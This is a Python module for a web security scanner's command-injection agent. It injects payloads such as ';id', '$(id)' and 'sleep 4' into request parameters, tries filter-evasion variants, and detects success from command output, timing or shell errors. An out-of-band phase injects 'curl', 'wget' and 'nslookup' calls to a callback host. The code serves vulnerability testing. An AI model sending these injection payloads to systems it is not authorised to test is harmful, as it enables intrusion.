"""
Command injection agent — tests for OS command injection via multiple vectors.

Strategy:
  1. Inline output: inject `id` / `whoami` and look for uid=/username in response
  2. Time-based blind: inject `sleep 4` / `ping -c 4` and measure response delay
  3. Error-based: inject shell metacharacters and detect shell error patterns
  4. WAF bypass: encoding, whitespace variants, alternative separators

Safety: max 5s delay, detection only (id/whoami), no destructive commands.
"""

from __future__ import annotations

import re
from typing import TYPE_CHECKING, Callable, List, Optional

from dast.agents import probe_common
from dast.ai.agent_base import AgentFinding, VulnAgent
from dast.ai.coordinator import Coordinator
from dast.agents.block_detector import (
    detect_validation_filter,
    synthesize_validation_evasions,
)
from dast.payloads.loader import get_payloads
from dast.proxy.plugin_manager import log_event
from dast.scanners.active_checks import _fmt_http_pair, _send, scaled_delay_variant, serialize_time_probe, zero_delay_variant
from dast.scanners import collaborator as collab_api
from dast.utils.logger import get_logger

if TYPE_CHECKING:
    import httpx
    from dast.scanners.active_checks import CheckTarget
    from dast.scanners.collaborator import CollaboratorService

logger = get_logger(__name__)

_CMDI_OUTPUT_RE = re.compile(
    r"uid=\d+\(\w+\)|gid=\d+|root:.*:0:0:|"
    r"\\\\[a-zA-Z].*\\\\(Users|Windows)|"
    r"(nobody|www-data|apache|nginx|daemon):\w",
    re.I,
)

_WHOAMI_RE = re.compile(
    r"\b(root|www-data|apache|nginx|nobody|daemon|Administrator|SYSTEM)\b",
)

_SHELL_ERROR_RE = re.compile(
    r"(sh: \d+:|/bin/sh:|bash:.*command not found|"
    r"'.*' is not recognized as an internal|"
    r"The system cannot find|"
    r"Cannot run program|"
    r"java\.io\.IOException.*Process|"
    r"os\.popen|subprocess\.Popen|"
    r"Runtime\.getRuntime\(\)\.exec)",
    re.I,
)

# Time-based blind threshold — server must respond >3s slower than baseline
# Blind RCE proven by a callback. CLOSED allowlist — the
# command is built here from these templates only (never operator/LLM text),
# its sole effect is one HTTP request (or DNS lookup) to OUR collaborator with a per-payload
# token: no pipe, no redirection, no download-and-execute, nothing written
# (wget --spider fetches headers only). Every built payload still passes the
# triage/payload_safety gate before it is sent.
_OOB_WRAPPERS = (
    ";{cmd};",        # unix sequence
    "$({cmd})",       # unix command substitution
    "`{cmd}`",        # unix backticks
    "\n{cmd}\n",    # newline-separated (form fields, line-oriented shells)
    "& {cmd} &",      # windows/unix separator
)
# curl in every wrapper; wget (images without curl) only in the two most
# common unix contexts — 7 probes per param keeps the phase cheap.
_OOB_COMMANDS = (
    ("curl -s {url}", _OOB_WRAPPERS),
    ("wget -q --spider {url}", _OOB_WRAPPERS[:2]),
)
# DNS-only callback (5c): only when the collaborator SEES DNS (interactsh) — the
# local HTTP listener never would. Reaches targets whose HTTP egress is blocked
# but whose resolver still recurses; the token is a label of the queried name.
_OOB_DNS_COMMANDS = (
    ("nslookup {dns_host}", _OOB_WRAPPERS[:2]),
)
_OOB_SETTLE_S = 2.0


def build_oob_payloads(
    host: str,
    port: int,
    issue_token: Callable[[], str],
    url_for: Optional[Callable[[str], str]] = None,
    dns_host_for: Optional[Callable[[str], str]] = None,
) -> List[tuple]:
    """(payload, token) pairs from the closed allowlist. Payloads the safety
    gate flags are dropped (none should be — the gate is the backstop).

    ``url_for(token)`` builds the callback URL (default ``http://host:port/token``);
    ``dns_host_for(token)`` enables the nslookup templates with that hostname."""
    from dast.triage.payload_safety import classify

    def default_url(token: str) -> str:
        return f"http://{host}:{port}/{token}"

    build_url = url_for or default_url
    out: List[tuple] = []
    for template, wrappers in _OOB_COMMANDS:
        for wrapper in wrappers:
            token = issue_token()
            cmd = template.format(url=build_url(token))
            payload = wrapper.format(cmd=cmd)
            if classify(payload, "cmdi").is_destructive:
                continue
            out.append((payload, token))
    if dns_host_for is not None:
        for template, wrappers in _OOB_DNS_COMMANDS:
            for wrapper in wrappers:
                token = issue_token()
                payload = wrapper.format(cmd=template.format(dns_host=dns_host_for(token)))
                if classify(payload, "cmdi").is_destructive:
                    continue
                out.append((payload, token))
    return out


_TIME_THRESHOLD_S = 3.0
_SLEEP_DURATION = 4
# Read timeout for time-based blind probes: the injected sleep stacks on ambient
# latency under concurrent load, so the response must be allowed to return rather
# than be discarded as a timeout (see sqli_agent._TIME_PROBE_TIMEOUT_S).
_TIME_PROBE_TIMEOUT_S = 30.0
# sqlmap-style delay-scaling confirmation: re-probe with a distinct shorter sleep
# and require the measured delay to track the requested one. A real injection scales
# linearly; ambient jitter does not. The shorter probe must clearly delay AND the
# primary probe must add at least _SCALING_MARGIN_S more delay than it.
_CONFIRM_SLEEP_DURATION = 2
_CONFIRM_FLOOR_S = 1.2
_SCALING_MARGIN_S = 1.0


def _protocol_note(collaborator: "CollaboratorService", token: str) -> str:
    protocols = collab_api.hit_protocols(collaborator, token)
    return f" via {'/'.join(sorted(protocols))}" if protocols else ""


class CmdiAgent(VulnAgent):
    name = "Command Injection Agent"
    attack_type = "cmdi"
    description = "Tests for OS command injection via output reflection, time-based blind, and error disclosure"

    async def run(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        collaborator: Optional["CollaboratorService"] = None,
    ) -> List[AgentFinding]:
        findings: List[AgentFinding] = []

        params = [p for p in target.params if p.get("type") not in ("token", "boolean")]
        if not params:
            logger.debug("cmdi: no injectable params", url=target.url)
            return []

        logger.info("cmdi: testing %d param(s) on %s", len(params), target.url)

        # Baseline response captured for content diffing in the output phases. The
        # time-based phase does NOT rely on this single baseline for timing — it
        # pairs each SLEEP probe with an adjacent control instead (see
        # _probe_time_based), which is robust to ambient-load drift.
        baseline = await _send(client, target.method, target.url, target.headers, target.body)
        if not baseline:
            return []
        baseline_body = baseline.text[:4000]

        unix_basic = get_payloads("cmdi", "unix_basic") or [";id", "|id", "$(id)", "`id`"]
        unix_blind = get_payloads("cmdi", "unix_blind_time") or [
            f";sleep {_SLEEP_DURATION}", f"|sleep {_SLEEP_DURATION}",
            f"$(sleep {_SLEEP_DURATION})", f"`sleep {_SLEEP_DURATION}`",
        ]
        bypass_payloads = get_payloads("cmdi", "bypass") or []

        probe_params = params[:5]

        # Run the FAST content-based phases (output reflection + WAF-bypass output,
        # both a handful of quick requests) across EVERY param before the expensive
        # time-based blind phase (4 x ~5s sleeps per param). The injectable param is
        # not necessarily first — with header/cookie entrypoints expanded into the
        # param list, a real one (e.g. DVWA `ip`) can sit behind several
        # non-injectable ones. If each of those ran its 20s sleep sweep first, the
        # shared per-endpoint budget would be exhausted before the injectable
        # param's instant `;id` output check ever ran, forfeiting a confirmable
        # command injection to timeout (observed on DVWA /exec/: budget spent on
        # blind sleeps, kept_findings=0). Doing all the cheap output checks first
        # confirms output-reflected CMDi regardless of param ordering; time-based
        # blind is the last resort only when nothing reflected.
        # For the same reason each payload goes to every param before the next payload:
        # on a slow page the first param's whole list can use up the scan's time.
        named_params = [p for p in probe_params if p.get("name")]
        for probe, payloads in ((self._probe_output, unix_basic[:8]),
                                (self._probe_bypass_output, bypass_payloads[:12])):
            for payload in payloads:
                for param in named_params:
                    finding = await probe(target, client, param, [payload], baseline_body)
                    if finding:
                        return [finding]

        oob_unconfirmed: Optional[AgentFinding] = None
        if collaborator is not None:
            finding = await self._probe_oob(
                target, client, [p for p in probe_params if p.get("name")], collaborator)
            if finding and finding.bypass_validation:
                return [finding]
            # DNS-only interaction (left to the validator): not proof on its own —
            # the time-based phase still runs and wins if it confirms.
            oob_unconfirmed = finding

        for param in probe_params:
            if not param.get("name"):
                continue
            finding = await self._probe_time_based(
                target, client, param, unix_blind[:4]
            )
            if finding:
                return [finding]

        return [oob_unconfirmed] if oob_unconfirmed is not None else findings

    async def _probe_output(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        param: dict,
        payloads: List[str],
        baseline_body: str,
    ) -> Optional[AgentFinding]:
        """Phase 1: inject `id`/`whoami` variants and look for command output or a
        shell-error disclosure directly in the response (no delay involved)."""
        param_name = param["name"]
        queue = [str(p) for p in payloads]
        seen: set = set()
        adapted = False
        for payload in queue:
            if payload in seen:
                continue
            seen.add(payload)
            resp = await self._send_probe(target, client, param, payload)
            if not resp:
                continue
            body = resp.text[:4000]

            if not adapted:
                vfilter = detect_validation_filter(resp.status_code, body)
                if vfilter.is_filter:
                    adapted = True
                    self.observe("validation_filter", payload=payload, signal=vfilter.signal)
                    for ev in synthesize_validation_evasions("cmdi", payload, vfilter):
                        if ev not in seen and ev not in queue:
                            queue.append(ev)

            # Skip if payload is just echoed back
            if payload in body and not _CMDI_OUTPUT_RE.search(body):
                continue

            if _CMDI_OUTPUT_RE.search(body):
                # Verify it's not in the baseline
                if _CMDI_OUTPUT_RE.search(baseline_body):
                    continue
                raw_req, raw_resp = _fmt_http_pair(resp)
                log_event("agent", "finding",
                          f"CMDi output confirmed: {param_name} on {target.url}",
                          url=target.url, finding="Command Injection", source="agent")
                return AgentFinding(
                    title="OS Command Injection — Output Reflected",
                    proof_level=4,
                    proof_step="command_output",
                    severity="critical",
                    cwe="CWE-78",
                    attack_type="cmdi",
                    evidence=(
                        f"Parameter '{param_name}' with payload '{payload}' returned "
                        f"command output in response: '{_CMDI_OUTPUT_RE.search(body).group(0)}'\n\n"
                        f"Request:\n{raw_req}\n\nResponse:\n{raw_resp[:2000]}"
                    ),
                    confirmed=True,
                    payload=payload,
                    parameter=param_name,
                    url=target.url,
                    request_method=target.method,
                    bypass_validation=True,
                    raw_request=raw_req,
                    raw_response=raw_resp[:2000],
                )

            # Shell error pattern
            if _SHELL_ERROR_RE.search(body) and not _SHELL_ERROR_RE.search(baseline_body):
                raw_req, raw_resp = _fmt_http_pair(resp)
                return AgentFinding(
                    title="OS Command Injection — Shell Error Disclosure",
                    proof_level=2,
                    proof_step="shell_error",
                    severity="high",
                    cwe="CWE-78",
                    attack_type="cmdi",
                    evidence=(
                        f"Parameter '{param_name}' with payload '{payload}' triggered "
                        f"a shell error: '{_SHELL_ERROR_RE.search(body).group(0)}'. "
                        f"This confirms the parameter is passed to a shell command.\n\n"
                        f"Request:\n{raw_req}\n\nResponse:\n{raw_resp[:2000]}"
                    ),
                    confirmed=True,
                    payload=payload,
                    parameter=param_name,
                    url=target.url,
                    request_method=target.method,
                    raw_request=raw_req,
                    raw_response=raw_resp[:2000],
                )
        return None

    async def _probe_bypass_output(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        param: dict,
        payloads: List[str],
        baseline_body: str,
    ) -> Optional[AgentFinding]:
        """Phase 3: encoding / whitespace (IFS) / alternative-separator variants
        that still execute `id`, detected via the same output signature. Runs after
        the direct output probes so it only matters when a naive payload was filtered."""
        param_name = param["name"]
        queue = [str(p) for p in payloads]
        seen: set = set()
        adapted = False
        for payload in queue:
            if payload in seen:
                continue
            seen.add(payload)
            resp = await self._send_probe(target, client, param, payload)
            if not resp:
                continue
            body = resp.text[:4000]

            if not adapted:
                vfilter = detect_validation_filter(resp.status_code, body)
                if vfilter.is_filter:
                    adapted = True
                    self.observe("validation_filter", payload=payload, signal=vfilter.signal)
                    for ev in synthesize_validation_evasions("cmdi", payload, vfilter):
                        if ev not in seen and ev not in queue:
                            queue.append(ev)

            # Skip if payload is just echoed back without executing
            if payload in body and not _CMDI_OUTPUT_RE.search(body):
                continue

            if _CMDI_OUTPUT_RE.search(body) and not _CMDI_OUTPUT_RE.search(baseline_body):
                raw_req, raw_resp = _fmt_http_pair(resp)
                log_event("agent", "finding",
                          f"CMDi WAF bypass confirmed: {param_name} on {target.url}",
                          url=target.url, finding="Command Injection", source="agent")
                return AgentFinding(
                    title="OS Command Injection — WAF Bypass",
                    proof_level=4,
                    proof_step="command_output",
                    severity="critical",
                    cwe="CWE-78",
                    attack_type="cmdi",
                    evidence=(
                        f"Parameter '{param_name}' with bypass payload '{payload}' returned "
                        f"command output after direct payloads were filtered: "
                        f"'{_CMDI_OUTPUT_RE.search(body).group(0)}'\n\n"
                        f"Request:\n{raw_req}\n\nResponse:\n{raw_resp[:2000]}"
                    ),
                    confirmed=True,
                    payload=payload,
                    parameter=param_name,
                    url=target.url,
                    request_method=target.method,
                    bypass_validation=True,
                    raw_request=raw_req,
                    raw_response=raw_resp[:2000],
                )
        return None

    async def _timed_send(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        param: dict,
        value: str,
    ) -> tuple[float, Optional["httpx.Response"]]:
        """Inject `value` into `param` and return (server_elapsed_s, response).

        Uses httpx's `.elapsed` (server round-trip only) rather than wall-clock, so
        time waiting to acquire the shared probe semaphore under concurrent load
        does not pollute timing — see active_checks.response_elapsed_ms."""
        ms, resp = await probe_common.timed_probe_ms(
            self._send_probe, target, client, param, value, _TIME_PROBE_TIMEOUT_S,
        )
        return ms / 1000.0, resp

    async def _send_probe(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        param: dict,
        payload: str,
        timeout: "Optional[float]" = None,
    ) -> Optional["httpx.Response"]:
        """Inject `payload` into `param` at its recorded location and send. Body
        params (e.g. DVWA /exec/ `ip`, submitted as form fields) MUST be injected
        into the body, not the query string — the server reads them from the body, so
        query injection silently misses the vulnerable code path. Header, cookie and
        multipart params are injected where they live too; query is the fallback only
        for an unrecognised location."""
        return await probe_common.send_probe(
            target, client, param, payload,
            timeout=timeout, send=_send,
            locations=probe_common.LOCATIONS_CMDI, query_fallback=True,
            forward_payload=True,
        )

    async def _probe_oob(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        params: List[dict],
        collaborator: "CollaboratorService",
    ) -> Optional[AgentFinding]:
        """Blind RCE by callback: send every allowlisted OOB payload into every
        param, settle ONCE for the endpoint, then check each payload's OWN token
        (concurrent agents cannot attribute each other's callbacks). A token
        hit = the command ran."""
        import asyncio

        def url_for(token: str) -> str:
            return collab_api.callback_url(collaborator, token)

        def dns_host_for(token: str) -> str:
            return collab_api.callback_host(collaborator, token)

        dns_capable = collab_api.supports(collaborator, "dns")

        def proven(payload: str, token: str) -> bool:
            # A hit is proof of execution only when it is more than a bare DNS
            # lookup on a curl/wget payload (a resolver/WAF/log pipeline resolves
            # hosts it merely sees). An nslookup payload's whole point IS the DNS
            # lookup, so for it DNS alone counts. hit_protocols is None on the
            # local listener (HTTP-only), so != {"dns"} and behaviour is unchanged.
            return collaborator.was_hit(token) and (
                "nslookup" in payload
                or collab_api.hit_protocols(collaborator, token) != {"dns"})

        sent: List[tuple] = []
        for param in params:
            for payload, token in build_oob_payloads(
                    collaborator.host, collaborator.port, collaborator.issue_token,
                    url_for=url_for, dns_host_for=dns_host_for if dns_capable else None):
                resp = await self._send_probe(target, client, param, payload)
                sent.append((param, payload, token, resp))
                if proven(payload, token):
                    break
            if sent and proven(sent[-1][1], sent[-1][2]):
                break
        if not sent:
            return None
        if not any(proven(p, t) for _, p, t, _ in sent):
            await asyncio.sleep(collab_api.settle_seconds(collaborator, _OOB_SETTLE_S))
            await collab_api.sync(collaborator)
        dns_only: Optional[tuple] = None
        for param, payload, token, resp in sent:
            if not collaborator.was_hit(token):
                continue
            if "nslookup" not in payload and \
                    collab_api.hit_protocols(collaborator, token) == {"dns"}:
                # A curl/wget payload whose callback host was only RESOLVED: no
                # HTTP request arrived, so the command is not proven to have run
                # (a URL scanner, WAF or log pipeline resolves hostnames it sees
                # in input too — the same reason the SSRF agent does not confirm
                # on DNS alone). Keep looking for a real callback; report this
                # one unconfirmed if nothing stronger turns up.
                dns_only = dns_only or (param, payload, token, resp)
                continue
            raw_req, raw_resp = _fmt_http_pair(resp) if resp is not None else ("", "")
            log_event("cmdi", "finding",
                      f"Blind command injection confirmed by OOB callback on {target.url}",
                      url=target.url, finding="cmdi OOB", source="agent")
            return AgentFinding(
                title="OS Command Injection — Blind (OOB Callback)",
                proof_level=4,
                proof_step="oob_callback",
                severity="critical",
                cwe="CWE-78",
                attack_type="cmdi",
                evidence=(
                    f"Parameter '{param['name']}' with payload {payload!r} made the server "
                    f"call back to the collaborator with token {token!r}"
                    f"{_protocol_note(collaborator, token)} — the injected command executed "
                    f"(allowlisted callback only: one HTTP request or DNS lookup, nothing written)."
                ),
                confirmed=True,
                payload=payload,
                parameter=param["name"],
                url=target.url,
                request_method=target.method,
                bypass_validation=True,
                raw_request=raw_req,
                raw_response=raw_resp[:2000],
                extracted_data={"note": "command execution proven by token-scoped callback",
                                "callback_token": token},
            )
        if dns_only is not None:
            param, payload, token, resp = dns_only
            raw_req, raw_resp = _fmt_http_pair(resp) if resp is not None else ("", "")
            return AgentFinding(
                title="External Service Interaction (DNS) — Possible Blind Command Injection",
                proof_level=2,
                proof_step="dns_lookup_only",
                severity="medium",
                cwe="CWE-78",
                attack_type="cmdi",
                evidence=(
                    f"Parameter '{param['name']}' with payload {payload!r}: the collaborator "
                    f"host for token {token!r} was resolved (DNS) but the HTTP request the "
                    f"injected command would make never arrived — the server (or something in "
                    f"front of it) looked the host up; command execution is not proven."
                ),
                payload=payload,
                parameter=param["name"],
                url=target.url,
                request_method=target.method,
                bypass_validation=False,
                raw_request=raw_req,
                raw_response=raw_resp[:2000],
            )
        return None

    async def _probe_time_based(
        self,
        target: "CheckTarget",
        client: "httpx.AsyncClient",
        param: dict,
        payloads: List[str],
    ) -> Optional[AgentFinding]:
        """Phase 2: time-based blind — inject `sleep N` variants and confirm the
        response is >threshold slower than an ADJACENT control. The expensive phase
        (each probe costs a full ~5s delay), so it runs last, only when nothing
        reflected.

        Each sleep probe is compared against a FALSE control sent immediately
        before it: the same payload with the sleep duration zeroed (sqlmap's
        true/false differential). Both take the identical injection path and share
        the same ambient-load epoch, so the delta isolates the server-side sleep.
        Both the candidate pair AND the confirmation are taken under a SINGLE hold of
        the global time-probe lock so no other agent's SLEEP is in flight (a
        concurrent sleep pins a target worker and inflated round-trips to >10s,
        starving the budget) — and, critically, so the confirm cannot re-queue behind
        other endpoints' time-probe loops on this contended lock and starve until the
        per-endpoint deadline cancels the agent mid-confirm. The confirmation
        re-probes with a distinct shorter sleep and requires the measured delay to
        track the requested one (delay scaling, sqlmap's method): load spikes are
        transient and uncorrelated with the requested sleep, an injected sleep scales
        every time."""
        param_name = param["name"]
        for payload in payloads:
            payload = str(payload)
            control_value = zero_delay_variant(payload) or "1"

            confirmed = False
            confirm_payload: Optional[str] = None
            resp = resp2 = None
            delta_s = confirm_delta_s = 0.0
            evidence_tail = ""
            async with serialize_time_probe():
                control_s, probe_s, resp = await probe_common.time_candidate_pair(
                    self._send_probe, target, client, param, payload, control_value,
                    _TIME_PROBE_TIMEOUT_S,
                )
                delta_s = probe_s - control_s
                candidate = (
                    resp is not None
                    and delta_s >= _TIME_THRESHOLD_S
                    and probe_s >= _TIME_THRESHOLD_S
                )
                logger.debug(
                    "cmdi time-based probe", param=param_name, payload=payload,
                    control_value=control_value,
                    control_s=round(control_s, 2), probe_s=round(probe_s, 2),
                    delta_s=round(delta_s, 2), candidate=candidate,
                )

                if candidate:
                    # Confirm by delay scaling (sqlmap's method): re-probe with a
                    # distinct shorter sleep and require the measured delay to track
                    # the requested one. Falls back to reproducing the same delay when
                    # the payload has no rewritable sleep construct. Still under the
                    # lock held above.
                    confirm_payload = scaled_delay_variant(payload, _CONFIRM_SLEEP_DURATION)
                    if confirm_payload is None:
                        control2_s, _ = await self._timed_send(target, client, param, control_value)
                        confirm_s, resp2 = await self._timed_send(target, client, param, payload)
                        confirm_delta_s = confirm_s - control2_s
                        confirmed = (
                            resp2 is not None
                            and confirm_delta_s >= _TIME_THRESHOLD_S
                            and confirm_s >= _TIME_THRESHOLD_S
                        )
                        evidence_tail = (
                            f"delayed the response {delta_s:.1f}s then {confirm_delta_s:.1f}s "
                            f"(reproduced) over a matched zero-delay control ('{control_value}')"
                        )
                    else:
                        confirmed, confirm_delta_ms, resp2 = await probe_common.time_confirm_scaling(
                            self._send_probe, target, client, param, payload, control_value,
                            primary_delta_ms=delta_s * 1000.0,
                            confirm_delay_s=_CONFIRM_SLEEP_DURATION,
                            confirm_floor_ms=_CONFIRM_FLOOR_S * 1000.0,
                            scaling_margin_ms=_SCALING_MARGIN_S * 1000.0,
                            timeout_s=_TIME_PROBE_TIMEOUT_S,
                        )
                        confirm_delta_s = confirm_delta_ms / 1000.0  # shared core reports ms
                        evidence_tail = (
                            f"delayed the response {delta_s:.1f}s for a {_SLEEP_DURATION}s sleep versus "
                            f"{confirm_delta_s:.1f}s for a {_CONFIRM_SLEEP_DURATION}s sleep over a matched "
                            f"zero-delay control ('{control_value}') — the delay scales with the requested "
                            f"sleep, proving it is attacker-controlled"
                        )
                    logger.debug(
                        "cmdi time-based re-confirm", param=param_name, payload=payload,
                        confirm_payload=confirm_payload,
                        confirm_delta_s=round(confirm_delta_s, 2),
                        delta_s=round(delta_s, 2), confirmed=confirmed,
                    )

            if not confirmed:
                continue

            confirm_resp = resp2 if resp2 is not None else resp
            raw_req, raw_resp = _fmt_http_pair(confirm_resp)
            log_event("agent", "finding",
                      f"CMDi blind: {param_name} delayed {delta_s:.1f}s on {target.url}",
                      url=target.url, finding="Blind CMDi", source="agent")
            return AgentFinding(
                title="OS Command Injection — Time-Based Blind",
                proof_level=3,
                proof_step="time_scaling",
                severity="critical",
                cwe="CWE-78",
                attack_type="cmdi",
                evidence=(
                    f"Parameter '{param_name}' with payload '{payload}' {evidence_tail}.\n\n"
                    f"Request:\n{raw_req}\n\nResponse:\n{raw_resp[:2000]}"
                ),
                confirmed=True,
                payload=payload,
                parameter=param_name,
                url=target.url,
                request_method=target.method,
                bypass_validation=True,
                raw_request=raw_req,
                raw_response=raw_resp[:2000],
            )
        return None


Coordinator.register(CmdiAgent)
